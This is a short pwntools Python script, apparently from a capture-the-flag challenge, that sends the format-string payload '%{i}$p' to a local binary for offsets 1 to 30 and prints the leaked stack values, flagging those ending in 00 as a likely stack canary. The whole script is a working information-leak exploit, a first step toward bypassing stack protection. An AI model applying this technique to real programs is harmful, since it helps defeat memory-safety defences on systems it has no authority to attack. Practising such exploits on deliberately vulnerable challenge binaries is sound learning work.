
from pwn import *

context.log_level = "error"

BINARY = "./chall"

for i in range(1, 31):
    p = process(BINARY)

    p.recvuntil(b"> ")
    p.sendline(f"%{i}$p".encode())

    p.recvuntil(b"Aku tau kamu suka burung kenari, ")
    leak = p.recvline().strip().decode()

    print(f"{i:2}: {leak}")

    if leak.startswith("0x") and leak.endswith("00"):
        print(f"\nPossible canary at %{i}$p -> {leak}\n")

    p.close()
